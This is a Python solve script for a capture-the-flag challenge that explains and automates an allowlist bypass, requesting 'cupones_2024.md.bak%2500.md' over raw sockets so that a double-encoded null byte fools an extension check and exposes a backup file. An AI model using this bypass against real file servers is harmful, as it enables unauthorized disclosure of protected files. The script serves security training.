#!/usr/bin/env python3
"""Solve Respaldo Olvidado (TH #3) — allowlist bypass via `%2500`.

The server only serves `.md`/`.pdf` under `/ftp/` (case-sensitive `endswith`,
checked BEFORE existence). The 2024 coupon backup was left as
`cupones_2024.md.bak`, so a direct request is 403.

Requesting `NAME%2500.md` makes the check see `NAME%00.md` (passes the
allowlist) and the lookup then truncates at the `%00` marker, opening `NAME`
with any extension.

Stdlib only. Usage: python3 solve.py
"""
import re
import socket
import sys
import time

HOST = "chals.tropicalhunters.com"
PORT = 9014
FLAG_RE = re.compile(rb"TH\{[^}\s]+\}")


def req(path: str, timeout: float = 8.0, retries: int = 5) -> tuple[str, int, bytes]:
    """Raw socket GET: urllib would re-encode `%` -> `%25` and break the payload."""
    last = "ERR"
    for attempt in range(retries):
        try:
            s = socket.create_connection((HOST, PORT), timeout)
            s.sendall(f"GET {path} HTTP/1.0\r\nHost: {HOST}\r\n\r\n".encode())
            buf = b""
            while True:
                chunk = s.recv(65536)
                if not chunk:
                    break
                buf += chunk
            s.close()
            head, _, body = buf.partition(b"\r\n\r\n")
            status = head.split(b"\r\n")[0].decode("latin1")
            return status, len(body), body
        except OSError as exc:
            last = f"ERR {type(exc).__name__}"
            time.sleep(2)
    return last, 0, b""


def main() -> int:
    target = "/ftp/cupones_2024.md.bak"

    status, size, body = req(target)
    print(f"[1] GET {target}")
    print(f"    -> {status} ({size} B)  # direct: allowlist rejects .bak")

    payload = target + "%2500.md"
    status, size, body = req(payload)
    print(f"[2] GET {payload}")
    print(f"    -> {status} ({size} B)")

    match = FLAG_RE.search(body)
    if not match:
        print("[-] no flag found", file=sys.stderr)
        return 1

    flag = match.group(0).decode()
    print(f"[+] {flag}")
    return 0


if __name__ == "__main__":
    sys.exit(main())
